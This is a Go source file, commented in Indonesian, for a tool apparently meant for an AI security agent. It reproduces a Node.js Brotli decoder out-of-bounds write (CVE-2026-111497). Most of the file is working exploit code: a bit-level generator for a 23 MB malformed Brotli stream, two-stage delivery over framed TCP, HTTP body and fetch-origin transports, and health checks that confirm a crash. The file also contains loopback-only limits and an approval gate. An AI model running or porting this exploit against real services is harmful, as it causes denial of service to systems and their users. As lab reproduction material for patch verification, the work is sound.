package tools

// node_brotli_trigger — reproduksi CVE-2026-111497 (out-of-bounds write
// di decoder Brotli Node.js) pada lab LOOPBACK, mengikuti batas aman
// POC upstream (dimasma0305/CVE-2026-111497-POC).
//
// EKSPLOITASI NATIVE, BOUNDED (DESIGN/TOOLS.md §2, DESIGN/SECURITY.md):
//   - RiskLevel=high → gate manifest M-A (persetujuan user per task).
//   - Stream Brotli TETAP dibangun tool dan diverifikasi SHA-256
//     (b7a6508e…), jadi tidak ada payload dari model. Tiga transport
//     TETAP: framed TCP (layanan record/stock-node reference lab), body
//     HTTP ber-Content-Encoding: br, dan origin lokal TRANSIEN yang
//     di-fetch target. Tidak ada perintah, URL, atau kredensial dari
//     model.
//   - Target DIBATASI loopback (127.0.0.1, ::1, localhost) — sama
//     dengan resolve_loopback() di POC upstream, termasuk penolakan bila
//     hostname me-resolve ke alamat non-loopback.
//   - Konfirmasi DIFERENSIAL: layanan wajib sehat sebelum trigger
//     (PONG pada framed / 200+PONG pada HTTP), lalu empat pemeriksaan
//     pasca-trigger harus gagal. Build yang dipatch menolak stream
//     (ERR … / ERR__ERROR_FORMAT_BLOCK_SWITCH / decompression error) dan
//     TETAP sehat → dilaporkan `rejected`, bukan `confirmed`.
//   - Profil RCE upstream (Node v24.9.0 worker lab) TIDAK
//     diimplementasikan: bukti RCE di sana bergantung pada offset biner
//     dan urutan alokasi yang persis untuk image lab tertentu. Tool ini
//     hanya mengklaim dampak ketersediaan (DoS) dan penolakan stream.
//   - Cap target keras; trigger ±23 MB dikirim satu per satu.

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"io"
	"math/bits"
	"net"
	"net/http"
	"net/url"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"time"

	"agent1337/internal/registry"
)

const (
	// nodeBrotliMaxTargets sengaja kecil: satu trigger ±23 MB dan
	// target bisa mati karenanya.
	nodeBrotliMaxTargets = 4

	// nodeBrotliTriggerSHA256 mengunci stream ke POC upstream. Bila
	// port generator melenceng, tool menolak jalan (bukan mengirim
	// payload yang belum terbukti).
	nodeBrotliTriggerSHA256 = "b7a6508eb39ef57ae5e3fdf9aa85540071a06eff5d5b5a2d359fc8e1768e4df4"
	nodeBrotliTriggerSize   = 23068690

	// nodeBrotliMaxLine batas baris protokol framed (ACK/PONG/ERR).
	nodeBrotliMaxLine = 256

	// nodeBrotliHealthAttempts/Gap: empat pemeriksaan pasca-trigger
	// dengan jeda 250 ms — cukup untuk proses yang mati beberapa saat
	// setelah decoder error.
	nodeBrotliHealthAttempts = 4
	nodeBrotliHealthGap      = 250 * time.Millisecond

	// nodeBrotliStageGap jeda antar-stage; meniru POC (0,5 dtk) supaya
	// decoder sempat memproses stage pertama sebelum stage kedua.
	nodeBrotliStageGap = 500 * time.Millisecond

	// nodeBrotliMaxResponse potongan respons HTTP yang dievaluasi.
	nodeBrotliMaxResponse = 4096

	// nodeBrotliOriginWait batas tunggu origin menerima request target.
	nodeBrotliOriginWait = 10 * time.Second
)

// nodeBrotliTarget target yang sudah divalidasi: URL asli + host/port
// yang dipakai transport framed.
type nodeBrotliTarget struct {
	raw  string
	u    *url.URL
	host string // 127.0.0.1 | ::1 | localhost
	port string // port efektif (framed: default 3000)
}

// NodeBrotliTrigger membuat tool `node_brotli_trigger`.
func NodeBrotliTrigger() *registry.Tool {
	return &registry.Tool{
		Name:        "node_brotli_trigger",
		Version:     "1.0.0",
		Category:    "web",
		Kind:        registry.KindScanner,
		RiskLevel:   registry.RiskHigh,
		InputKind:   registry.InputNetwork,
		MitreID:     "T1499",
		MitreName:   "Endpoint Denial of Service",
		ChainStates: []string{"confirmed"},
		MaxTargets:  nodeBrotliMaxTargets,
		Description: "Reproduce CVE-2026-111497 (out-of-bounds write in Node.js's Brotli decoder) on loopback labs only, matching the upstream PoC's safety boundary. The tool generates the fixed malformed Brotli stream (SHA-256 pinned) and delivers it through one fixed transport: framed TCP (reference record/stock-node service), an HTTP request body with Content-Encoding: br, or a transient local origin that the target fetches. Confirmation is differential: the lab must answer its health check before the attempt, then four post-trigger checks must all fail. A patched build rejects the stream (ERR / ERR__ERROR_FORMAT_BLOCK_SWITCH / decompression error) and stays healthy, which is reported as rejected, not confirmed. Targets are restricted to 127.0.0.1, ::1 and localhost. There is no model-supplied payload, command, URL, or callback, and the upstream RCE profiles are not implemented — this tool proves availability impact and stream rejection only. Requires user approval.",
		Params: []registry.Param{
			{Name: "targets", Type: registry.ParamURL, Required: true,
				Description: "Loopback lab URL(s), e.g. http://127.0.0.1:3000. framed uses the URL's host:port (default port 3000); http_body/http_fetch use its scheme, host and port. Only 127.0.0.1, ::1 and localhost are accepted"},
			{Name: "transport", Type: registry.ParamEnum, Default: "framed",
				Enum:        []string{"framed", "http_body", "http_fetch"},
				Description: "Delivery: framed (4-byte length-prefixed TCP), http_body (POST body with Content-Encoding: br), http_fetch (target fetches a transient local origin)"},
			{Name: "path", Type: registry.ParamString, Default: "",
				Description: "HTTP path: request path for http_body (default /upload) or fetch endpoint for http_fetch (default /fetch); ignored by framed"},
			{Name: "health_path", Type: registry.ParamString, Default: "/health",
				Description: "HTTP health path (http_body/http_fetch); must return 200 with PONG before the attempt and after it"},
			{Name: "content_type", Type: registry.ParamString, Default: "application/octet-stream",
				Description: "Content-Type for http_body (e.g. application/json for Express/NestJS/Koa body-parser labs)"},
			{Name: "origin_bind", Type: registry.ParamString, Default: "127.0.0.1:0",
				Description: "http_fetch only: literal IP:port for the transient origin (port 0 = ephemeral); must be an address the target can reach"},
			{Name: "origin_host", Type: registry.ParamString, Default: "",
				Description: "http_fetch only: host the target uses to reach the origin (default: the bound IP); useful for Docker labs (e.g. host.docker.internal)"},
			{Name: "timeout_ms", Type: registry.ParamInt, Default: int64(60000), Min: i64(1000), Max: i64(120000),
				Description: "Per-request timeout in milliseconds (the trigger is ~23 MB, so allow time to decode)"},
		},
		Run: runNodeBrotliTrigger,
	}
}

// nodeBrotliBits penulis bit LSB-first yang sama dengan POC Python.
type nodeBrotliBits struct {
	data  []byte
	value uint64
	used  uint
}

func (b *nodeBrotliBits) put(value uint64, count uint) {
	for i := uint(0); i < count; i++ {
		b.value |= ((value >> i) & 1) << b.used
		b.used++
		if b.used == 8 {
			b.data = append(b.data, byte(b.value))
			b.value = 0
			b.used = 0
		}
	}
}

func (b *nodeBrotliBits) aligned(raw []byte) error {
	if b.used != 0 {
		return fmt.Errorf("writer tidak byte-aligned")
	}
	b.data = append(b.data, raw...)
	return nil
}

func (b *nodeBrotliBits) finish() []byte {
	if b.used != 0 {
		b.data = append(b.data, byte(b.value))
		b.value = 0
		b.used = 0
	}
	return b.data
}

// nodeBrotliOneSymbolTree menulis pohon Huffman simbol tunggal.
func nodeBrotliOneSymbolTree(b *nodeBrotliBits, alphabetSize int, symbol uint64) {
	b.put(1, 2)
	b.put(0, 2)
	b.put(symbol, uint(bits.Len(uint(alphabetSize-1))))
}

// nodeBrotliVarLenU8 menulis integer berlebar variabel ala Brotli.
func nodeBrotliVarLenU8(b *nodeBrotliBits, value uint64) {
	if value == 0 {
		b.put(0, 1)
		return
	}
	b.put(1, 1)
	if value == 1 {
		b.put(0, 3)
		return
	}
	width := uint(bits.Len64(value)) - 1
	b.put(uint64(width), 3)
	b.put(value-(1<<width), width)
}

// nodeBrotliStream membangun stream Brotli malformed TETAP dari POC
// upstream. Deterministik: input tetap → byte tetap.
func nodeBrotliStream() ([]byte, error) {
	b := &nodeBrotliBits{}

	b.put(1, 1)
	b.put(0, 3)
	b.put(2, 3)

	b.put(0, 1)
	b.put(2, 2)
	b.put(0xFFFFFF, 24)
	b.put(0, 1)

	nodeBrotliVarLenU8(b, 0)
	nodeBrotliVarLenU8(b, 1)
	nodeBrotliOneSymbolTree(b, 4, 0)
	nodeBrotliOneSymbolTree(b, 26, 25)
	b.put(0xFFFFFF, 24)
	nodeBrotliVarLenU8(b, 0)
	b.put(3, 6)
	b.put(0, 2)
	nodeBrotliVarLenU8(b, 0)
	nodeBrotliVarLenU8(b, 0)

	nodeBrotliOneSymbolTree(b, 256, 0)
	nodeBrotliOneSymbolTree(b, 704, 130)
	nodeBrotliOneSymbolTree(b, 704, 130)
	nodeBrotliOneSymbolTree(b, 400, 184)

	const (
		distanceExtra = 4
		commandCount  = 1 << 24
	)
	completed := 0
	for b.used != 0 && completed < commandCount {
		b.put(distanceExtra, 11)
		completed++
	}

	group := &nodeBrotliBits{}
	for i := 0; i < 8; i++ {
		group.put(distanceExtra, 11)
	}
	groupBytes := group.finish()
	groups := (commandCount - completed) / 8
	tail := (commandCount - completed) % 8
	if err := b.aligned(bytes.Repeat(groupBytes, groups)); err != nil {
		return nil, err
	}
	for i := 0; i < tail; i++ {
		b.put(distanceExtra, 11)
	}
	return b.finish(), nil
}

// nodeBrotliStages menghasilkan dua stage trigger + memverifikasi
// SHA-256 stream terhadap konstanta POC.
func nodeBrotliStages() (first, second []byte, err error) {
	trigger, err := nodeBrotliStream()
	if err != nil {
		return nil, nil, err
	}
	if len(trigger) != nodeBrotliTriggerSize {
		return nil, nil, fmt.Errorf("ukuran trigger %d, ingin %d", len(trigger), nodeBrotliTriggerSize)
	}
	sum := sha256.Sum256(trigger)
	if got := hex.EncodeToString(sum[:]); got != nodeBrotliTriggerSHA256 {
		return nil, nil, fmt.Errorf("hash trigger %s tidak cocok dengan POC", got)
	}

	first = make([]byte, len(trigger)+3)
	copy(first, trigger)

	second = make([]byte, 127)
	second[7] = 8
	binary.LittleEndian.PutUint32(second[15:], 0x7FFFFFFF)
	binary.LittleEndian.PutUint32(second[19:], 0x7FFFFFFF)
	binary.LittleEndian.PutUint32(second[23:], 0x7FFFFFFF)
	return first, second, nil
}

// nodeBrotliParseTarget memvalidasi URL target: http(s), loopback saja,
// dan resolusi tetap loopback (anti DNS-rebinding).
func nodeBrotliParseTarget(rawurl, transport string) (nodeBrotliTarget, error) {
	var t nodeBrotliTarget
	rawurl = strings.TrimSpace(rawurl)
	u, err := url.Parse(rawurl)
	if err != nil || u.Host == "" {
		return t, fmt.Errorf("URL target tidak valid")
	}
	scheme := strings.ToLower(u.Scheme)
	if scheme != "http" && scheme != "https" {
		return t, fmt.Errorf("skema harus http atau https")
	}
	host := strings.ToLower(u.Hostname())
	switch host {
	case "127.0.0.1", "::1", "localhost":
	default:
		return t, fmt.Errorf("target harus loopback (127.0.0.1, ::1, localhost) seperti POC upstream: %q", host)
	}
	ips, err := net.LookupIP(host)
	if err != nil || len(ips) == 0 {
		return t, fmt.Errorf("host tidak dapat di-resolve: %s", host)
	}
	for _, ip := range ips {
		if !ip.IsLoopback() {
			return t, fmt.Errorf("host %s me-resolve ke non-loopback (%s) — ditolak", host, ip)
		}
	}

	port := u.Port()
	if port == "" {
		switch {
		case transport == "framed":
			port = "3000"
		case scheme == "https":
			port = "443"
		default:
			port = "80"
		}
	}
	u.Fragment = ""
	return nodeBrotliTarget{raw: rawurl, u: u, host: host, port: port}, nil
}

// nodeBrotliWriteAll menulis seluruh buffer (net.Conn.Write boleh
// short-write).
func nodeBrotliWriteAll(w io.Writer, data []byte) error {
	for len(data) > 0 {
		n, err := w.Write(data)
		if err != nil {
			return err
		}
		data = data[n:]
	}
	return nil
}

// nodeBrotliWriteFramed menulis satu frame: 4 byte panjang BE + body.
func nodeBrotliWriteFramed(w io.Writer, body []byte) error {
	var hdr [4]byte
	binary.BigEndian.PutUint32(hdr[:], uint32(len(body)))
	if err := nodeBrotliWriteAll(w, hdr[:]); err != nil {
		return err
	}
	return nodeBrotliWriteAll(w, body)
}

// nodeBrotliReadLine membaca satu baris protokol (≤256 byte).
func nodeBrotliReadLine(r io.Reader) string {
	var out []byte
	one := make([]byte, 1)
	for len(out) < nodeBrotliMaxLine {
		n, err := r.Read(one)
		if n == 1 {
			out = append(out, one[0])
			if one[0] == '\n' {
				break
			}
		}
		if err != nil {
			break
		}
	}
	return string(out)
}

// nodeBrotliDial membuka koneksi TCP ke target framed.
func nodeBrotliDial(ctx context.Context, t nodeBrotliTarget, timeout time.Duration) (net.Conn, error) {
	d := net.Dialer{Timeout: timeout}
	return d.DialContext(ctx, "tcp", net.JoinHostPort(t.host, t.port))
}

// nodeBrotliFramedHealth: frame kosong harus dijawab "PONG\n".
func nodeBrotliFramedHealth(ctx context.Context, t nodeBrotliTarget, timeout time.Duration) bool {
	conn, err := nodeBrotliDial(ctx, t, timeout)
	if err != nil {
		return false
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(timeout))
	if err := nodeBrotliWriteFramed(conn, nil); err != nil {
		return false
	}
	return nodeBrotliReadLine(conn) == "PONG\n"
}

// nodeBrotliFramedAttack mengirim kedua stage dan mengembalikan baris
// terakhir yang terlihat (ACK/ERR/DONE, atau kosong bila koneksi putus).
func nodeBrotliFramedAttack(ctx context.Context, t nodeBrotliTarget, timeout time.Duration, first, second []byte) (string, error) {
	conn, err := nodeBrotliDial(ctx, t, timeout)
	if err != nil {
		return "", err
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(timeout))

	if err := nodeBrotliWriteFramed(conn, first); err != nil {
		return "", err
	}
	ack := nodeBrotliReadLine(conn)
	if strings.HasPrefix(ack, "ERR ") {
		return ack, nil
	}
	if ack != "ACK\n" {
		return ack, fmt.Errorf("stage satu tidak diterima: %q", ack)
	}
	if err := nodeBrotliWriteFramed(conn, second); err != nil {
		// Koneksi putus setelah stage kedua justru indikasi crash.
		return "", nil
	}
	return nodeBrotliReadLine(conn), nil
}

// nodeBrotliHTTPClient client eksploitasi: redirect tidak diikuti.
func nodeBrotliHTTPClient(timeout time.Duration) *http.Client {
	return &http.Client{
		Timeout: timeout,
		CheckRedirect: func(*http.Request, []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
}

// nodeBrotliHTTPHealth GET health path; 200 + PONG = sehat.
func nodeBrotliHTTPHealth(ctx context.Context, c *http.Client, t nodeBrotliTarget, healthPath string, timeout time.Duration) bool {
	u := *t.u
	u.Path = healthPath
	u.RawQuery = ""
	u.Fragment = ""

	cctx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()
	req, err := http.NewRequestWithContext(cctx, http.MethodGet, u.String(), nil)
	if err != nil {
		return false
	}
	req.Header.Set("User-Agent", exploitUA)
	resp, err := c.Do(req)
	if err != nil {
		return false
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, nodeBrotliMaxResponse))
	return resp.StatusCode == http.StatusOK && bytes.Contains(body, []byte("PONG"))
}

// nodeBrotliDelayedReader menyisipkan jeda sebelum stage kedua dibaca
// transport — meniru dua stage POC tanpa menyalin body di memori.
type nodeBrotliDelayedReader struct {
	delay time.Duration
	r     io.Reader
	slept bool
}

func (d *nodeBrotliDelayedReader) Read(p []byte) (int, error) {
	if !d.slept {
		d.slept = true
		time.Sleep(d.delay)
	}
	return d.r.Read(p)
}

// nodeBrotliHTTPBodyAttack POST body chunked ber-Content-Encoding br.
// Error jaringan bukan kegagalan tool: target bisa mati saat membaca
// body, dan keputusan akhir tetap diambil dari pemeriksaan health.
func nodeBrotliHTTPBodyAttack(ctx context.Context, c *http.Client, t nodeBrotliTarget, path, contentType string, first, second []byte) (string, error) {
	u := *t.u
	u.Path = path
	u.RawQuery = ""
	u.Fragment = ""

	body := io.MultiReader(
		bytes.NewReader(first),
		&nodeBrotliDelayedReader{delay: nodeBrotliStageGap, r: bytes.NewReader(second)},
	)
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, u.String(), body)
	if err != nil {
		return "", err
	}
	req.ContentLength = -1
	req.TransferEncoding = []string{"chunked"}
	req.Header.Set("Content-Type", contentType)
	req.Header.Set("Content-Encoding", "br")
	req.Header.Set("Connection", "close")
	req.Header.Set("User-Agent", exploitUA)

	resp, err := c.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(resp.Body, nodeBrotliMaxResponse))
	return fmt.Sprintf("HTTP %d\n%s", resp.StatusCode, raw), nil
}

// nodeBrotliHTTPGet GET sederhana untuk endpoint fetch target.
func nodeBrotliHTTPGet(ctx context.Context, c *http.Client, rawurl string) (string, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, rawurl, nil)
	if err != nil {
		return "", err
	}
	req.Header.Set("User-Agent", exploitUA)
	resp, err := c.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(resp.Body, nodeBrotliMaxResponse))
	return fmt.Sprintf("HTTP %d\n%s", resp.StatusCode, raw), nil
}

// nodeBrotliWriteChunk menulis satu chunk transfer-encoding.
func nodeBrotliWriteChunk(w io.Writer, data []byte) error {
	if err := nodeBrotliWriteAll(w, []byte(strconv.FormatInt(int64(len(data)), 16)+"\r\n")); err != nil {
		return err
	}
	if err := nodeBrotliWriteAll(w, data); err != nil {
		return err
	}
	return nodeBrotliWriteAll(w, []byte("\r\n"))
}

// nodeBrotliOrigin origin lokal transien untuk http_fetch. Ia hidup
// hanya selama satu percobaan: satu koneksi dilayani, lalu listener dan
// koneksi ditutup. Close aman dipanggil kapan pun — termasuk saat target
// mati di tengah fetch, supaya goroutine pelayan tidak menunggu sampai
// batas waktu penuh.
type nodeBrotliOrigin struct {
	ln     net.Listener
	mu     sync.Mutex
	conn   net.Conn
	closed bool
}

func (o *nodeBrotliOrigin) setConn(conn net.Conn) bool {
	o.mu.Lock()
	defer o.mu.Unlock()
	if o.closed {
		return false
	}
	o.conn = conn
	return true
}

// Close menutup listener + koneksi yang sedang dilayani (idempoten).
func (o *nodeBrotliOrigin) Close() {
	o.mu.Lock()
	if o.closed {
		o.mu.Unlock()
		return
	}
	o.closed = true
	conn := o.conn
	o.mu.Unlock()

	_ = o.ln.Close()
	if conn != nil {
		_ = conn.Close()
	}
}

// nodeBrotliServeOrigin melayani SATU koneksi target dengan respons
// Brotli dua stage, lalu menutup. Tidak ada request kedua dan tidak ada
// persistensi — origin hidup hanya selama satu percobaan.
func nodeBrotliServeOrigin(o *nodeBrotliOrigin, first, second []byte, timeout time.Duration) error {
	if tl, ok := o.ln.(*net.TCPListener); ok {
		_ = tl.SetDeadline(time.Now().Add(timeout))
	}
	conn, err := o.ln.Accept()
	if err != nil {
		return fmt.Errorf("origin tidak menerima koneksi: %v", err)
	}
	if !o.setConn(conn) {
		_ = conn.Close()
		return fmt.Errorf("origin sudah ditutup")
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(timeout))

	var req []byte
	buf := make([]byte, 1024)
	for len(req) < 8192 && !bytes.Contains(req, []byte("\r\n\r\n")) {
		n, rerr := conn.Read(buf)
		if n > 0 {
			req = append(req, buf[:n]...)
		}
		if rerr != nil {
			break
		}
	}
	if !bytes.HasPrefix(req, []byte("GET ")) {
		return fmt.Errorf("origin menerima request non-GET")
	}

	header := "HTTP/1.1 200 OK\r\n" +
		"Content-Type: application/octet-stream\r\n" +
		"Content-Encoding: br\r\n" +
		"Transfer-Encoding: chunked\r\n" +
		"Connection: close\r\n\r\n"
	if err := nodeBrotliWriteAll(conn, []byte(header)); err != nil {
		return err
	}
	if err := nodeBrotliWriteChunk(conn, first); err != nil {
		return err
	}
	time.Sleep(nodeBrotliStageGap)
	if err := nodeBrotliWriteChunk(conn, second); err != nil {
		return err
	}
	return nodeBrotliWriteAll(conn, []byte("0\r\n\r\n"))
}

// nodeBrotliValidateBind memvalidasi alamat bind origin: IP literal
// (bukan hostname) dan bukan alamat unspecified.
func nodeBrotliValidateBind(addr string) error {
	host, _, err := net.SplitHostPort(addr)
	if err != nil {
		return fmt.Errorf("origin_bind %q tidak valid: %v (bentuk IP:port)", addr, err)
	}
	ip := net.ParseIP(host)
	if ip == nil {
		return fmt.Errorf("origin_bind harus IP literal, bukan hostname: %q", host)
	}
	if ip.IsUnspecified() {
		return fmt.Errorf("origin_bind %q tidak boleh alamat unspecified (0.0.0.0/::) — pakai IP yang bisa dijangkau target", addr)
	}
	return nil
}

// nodeBrotliValidateOriginHost memvalidasi host yang dipakai target
// untuk mencapai origin (hostname/IP sederhana, tanpa skema/path).
func nodeBrotliValidateOriginHost(host string) error {
	host = strings.TrimSpace(host)
	if host == "" {
		return fmt.Errorf("origin_host kosong")
	}
	for i := 0; i < len(host); i++ {
		c := host[i]
		ok := c >= 'a' && c <= 'z' || c >= 'A' && c <= 'Z' ||
			c >= '0' && c <= '9' || c == '.' || c == '-' || c == ':'
		if !ok {
			return fmt.Errorf("origin_host memuat karakter tidak didukung: %q", host)
		}
	}
	return nil
}

// nodeBrotliHTTPFetchAttack menjalankan origin transien sambil memicu
// endpoint fetch target. Origin hanya melayani satu koneksi.
func nodeBrotliHTTPFetchAttack(ctx context.Context, c *http.Client, t nodeBrotliTarget, path, originBind, originHost string, first, second []byte, timeout time.Duration) (string, error) {
	ln, err := net.Listen("tcp", originBind)
	if err != nil {
		return "", fmt.Errorf("gagal bind origin %s: %v", originBind, err)
	}
	origin := &nodeBrotliOrigin{ln: ln}
	defer origin.Close()

	addr, ok := ln.Addr().(*net.TCPAddr)
	if !ok {
		return "", fmt.Errorf("alamat origin tidak dikenali")
	}
	host := strings.TrimSpace(originHost)
	if host == "" {
		host = addr.IP.String()
	}
	originURL := "http://" + net.JoinHostPort(host, strconv.Itoa(addr.Port)) + "/payload"

	originWait := timeout
	if originWait > nodeBrotliOriginWait {
		originWait = nodeBrotliOriginWait
	}
	done := make(chan error, 1)
	go func() { done <- nodeBrotliServeOrigin(origin, first, second, originWait) }()

	u := *t.u
	u.Path = path
	q := url.Values{}
	q.Set("url", originURL)
	u.RawQuery = q.Encode()

	respText, respErr := nodeBrotliHTTPGet(ctx, c, u.String())
	if respErr != nil {
		// Target mati sebelum/selagi fetch: origin tidak akan pernah
		// menerima koneksi. Tutup listener + koneksi yang mungkin sudah
		// diterima supaya goroutine selesai, jangan tunggu batas penuh —
		// health check yang menentukan hasil.
		origin.Close()
		<-done
		return respText, respErr
	}

	select {
	case oerr := <-done:
		if oerr != nil {
			return respText, oerr
		}
	case <-time.After(originWait):
		origin.Close()
		return respText, fmt.Errorf("origin tidak menerima koneksi target")
	}
	return respText, nil
}

// nodeBrotliRejection: signature penolakan stream pada respons. Framed
// memakai prefiks "ERR "; HTTP memakai signature generik build yang
// dipatch (POC memakai matcher yang sama untuk kontrol fixed).
func nodeBrotliRejection(transport, response string) string {
	if transport == "framed" {
		if strings.HasPrefix(response, "ERR ") {
			return sanitizeDetail(strings.TrimSpace(response))
		}
		return ""
	}
	for _, sig := range []string{
		"ERR__ERROR_FORMAT_BLOCK_SWITCH",
		"Decompression failed",
		"ERR_BROTLI",
		"Internal Server Error",
	} {
		if strings.Contains(response, sig) {
			return sig
		}
	}
	return ""
}

// nodeBrotliResult satu baris artifact node_brotli_trigger.jsonl.
type nodeBrotliResult struct {
	Target       string `json:"target"`
	Transport    string `json:"transport"`
	State        string `json:"state"` // confirmed | rejected | survived | error
	HealthBefore bool   `json:"health_before"`
	HealthAfter  bool   `json:"health_after"`
	Rejection    string `json:"rejection,omitempty"`
	Response     string `json:"response,omitempty"`
	TriggerBytes int    `json:"trigger_bytes"`
	Note         string `json:"note,omitempty"`
}

func runNodeBrotliTrigger(ctx context.Context, in registry.Input, ev registry.Emitter) (registry.Output, error) {
	targets, err := urlParams(in.Params, "targets")
	if err != nil {
		return registry.Output{}, err
	}
	if len(targets) == 0 {
		return registry.Output{}, fmt.Errorf("targets kosong")
	}
	if len(targets) > nodeBrotliMaxTargets {
		targets = targets[:nodeBrotliMaxTargets]
		ev.Log("warn", fmt.Sprintf("targets dipotong pada %d", nodeBrotliMaxTargets))
	}

	transport := strParam(in.Params, "transport", "framed")
	switch transport {
	case "framed", "http_body", "http_fetch":
	default:
		return registry.Output{}, fmt.Errorf("transport tidak dikenal: %s", transport)
	}
	path := strParam(in.Params, "path", "")
	if path == "" {
		switch transport {
		case "http_body":
			path = "/upload"
		case "http_fetch":
			path = "/fetch"
		}
	}
	healthPath := strParam(in.Params, "health_path", "/health")
	contentType := strParam(in.Params, "content_type", "application/octet-stream")
	originBind := strParam(in.Params, "origin_bind", "127.0.0.1:0")
	originHost := strParam(in.Params, "origin_host", "")
	if transport == "http_fetch" {
		if err := nodeBrotliValidateBind(originBind); err != nil {
			return registry.Output{}, err
		}
		if originHost != "" {
			if err := nodeBrotliValidateOriginHost(originHost); err != nil {
				return registry.Output{}, err
			}
		}
	}

	timeoutMs := intParam(in.Params, "timeout_ms", 60000)
	if timeoutMs < 1000 {
		timeoutMs = 1000
	}
	if timeoutMs > 120000 {
		timeoutMs = 120000
	}
	timeout := time.Duration(timeoutMs) * time.Millisecond

	first, second, err := nodeBrotliStages()
	if err != nil {
		return registry.Output{}, err
	}
	ev.Log("info", fmt.Sprintf("trigger CVE-2026-111497 siap (%d byte, sha256 %s…)",
		len(first)-3, nodeBrotliTriggerSHA256[:16]))

	client := nodeBrotliHTTPClient(timeout)
	counters := map[string]int64{}
	var results []nodeBrotliResult
	var samples []string

	for i, raw := range targets {
		if err := ctx.Err(); err != nil {
			return registry.Output{}, fmt.Errorf("dibatalkan")
		}
		ev.Progress(int64(i), int64(len(targets)))

		res := nodeBrotliResult{Target: raw, Transport: transport, TriggerBytes: len(first)}
		target, perr := nodeBrotliParseTarget(raw, transport)
		if perr != nil {
			res.State = "error"
			res.Note = perr.Error()
			counters["errors"]++
			ev.Counter("errors", 1)
			ev.Row(registry.Row{Target: raw, State: "error", Detail: sanitizeDetail(perr.Error())})
			results = append(results, res)
			continue
		}

		healthTimeout := timeout
		if healthTimeout > time.Second {
			healthTimeout = time.Second
		}
		health := func() bool {
			if transport == "framed" {
				return nodeBrotliFramedHealth(ctx, target, healthTimeout)
			}
			return nodeBrotliHTTPHealth(ctx, client, target, healthPath, healthTimeout)
		}

		if !health() {
			res.State = "error"
			res.Note = "layanan tidak sehat sebelum trigger (health check gagal) — tidak ada klaim"
			counters["unhealthy_before"]++
			ev.Counter("unhealthy_before", 1)
			ev.Row(registry.Row{Target: raw, State: "error", Detail: sanitizeDetail(res.Note)})
			results = append(results, res)
			continue
		}
		res.HealthBefore = true
		counters["healthy_before"]++
		ev.Counter("healthy_before", 1)

		var response string
		switch transport {
		case "framed":
			response, err = nodeBrotliFramedAttack(ctx, target, timeout, first, second)
		case "http_body":
			response, err = nodeBrotliHTTPBodyAttack(ctx, client, target, path, contentType, first, second)
		case "http_fetch":
			response, err = nodeBrotliHTTPFetchAttack(ctx, client, target, path, originBind, originHost, first, second, timeout)
		}
		if err != nil {
			res.Note = err.Error()
			ev.Log("warn", fmt.Sprintf("%s: %v", raw, err))
		}
		res.Response = exploitPrintable(response, 200)

		// Pemeriksaan pasca-trigger: satu saja yang sehat = tidak ada
		// dampak ketersediaan yang terbukti.
		healthyAfter := false
		for attempt := 0; attempt < nodeBrotliHealthAttempts; attempt++ {
			if attempt > 0 {
				select {
				case <-ctx.Done():
				case <-time.After(nodeBrotliHealthGap):
				}
			}
			if health() {
				healthyAfter = true
				break
			}
		}
		res.HealthAfter = healthyAfter

		rejection := nodeBrotliRejection(transport, response)
		res.Rejection = rejection

		switch {
		case !healthyAfter:
			res.State = "confirmed"
			counters["confirmed"]++
			ev.Counter("confirmed", 1)
			if len(samples) < 20 {
				samples = append(samples, fmt.Sprintf("confirmed DoS CVE-2026-111497 @ %s (%s): health gagal %d× setelah trigger",
					raw, transport, nodeBrotliHealthAttempts))
			}
			ev.Row(registry.Row{
				Target: raw, State: "confirmed",
				Detail: sanitizeDetail(fmt.Sprintf("node Brotli OOB (%s): layanan tidak sehat pada %d pemeriksaan setelah trigger — DoS terkonfirmasi",
					transport, nodeBrotliHealthAttempts)),
				Extra: extraJSON(map[string]any{
					"transport": transport, "trigger_sha256": nodeBrotliTriggerSHA256,
					"health_before": true, "health_after": false,
				}),
			})
		case rejection != "":
			res.State = "rejected"
			counters["rejected"]++
			ev.Counter("rejected", 1)
			if len(samples) < 20 {
				samples = append(samples, fmt.Sprintf("rejected @ %s (%s): %s, layanan tetap sehat", raw, transport, rejection))
			}
			ev.Row(registry.Row{
				Target: raw, State: "rejected",
				Detail: sanitizeDetail(fmt.Sprintf("trigger ditolak (%s) dan layanan tetap sehat — konsisten dengan build yang dipatch", rejection)),
				Extra:  extraJSON(map[string]any{"transport": transport, "rejection": rejection}),
			})
		default:
			res.State = "survived"
			counters["survived"]++
			ev.Counter("survived", 1)
			if len(samples) < 20 {
				samples = append(samples, fmt.Sprintf("survived @ %s (%s): layanan tetap sehat tanpa signature penolakan", raw, transport))
			}
			ev.Row(registry.Row{
				Target: raw, State: "survived",
				Detail: sanitizeDetail("layanan tetap sehat setelah trigger tanpa signature penolakan — target mungkin sudah dipatch, tidak memakai decoder pada jalur ini, atau trigger tidak sampai"),
				Extra:  extraJSON(map[string]any{"transport": transport}),
			})
		}
		results = append(results, res)
	}
	ev.Progress(1, 1)

	if len(samples) == 0 {
		samples = append(samples, "tidak ada target yang mencapai konfirmasi DoS")
	}

	notes := []string{
		"BOUNDED: stream Brotli TETAP (SHA-256 " + nodeBrotliTriggerSHA256 + ") dibangun tool; tidak ada payload, perintah, URL, atau callback dari model",
		"target DIBATASI loopback (127.0.0.1/::1/localhost), mengikuti resolve_loopback() POC upstream",
		fmt.Sprintf("konfirmasi diferensial: health baseline wajib sehat, lalu %d pemeriksaan pasca-trigger harus gagal; build yang dipatch menolak stream dan tetap sehat", nodeBrotliHealthAttempts),
		"trigger berukuran ±23 MB dan menurunkan ketersediaan layanan — hanya untuk lab/target yang berhak diuji",
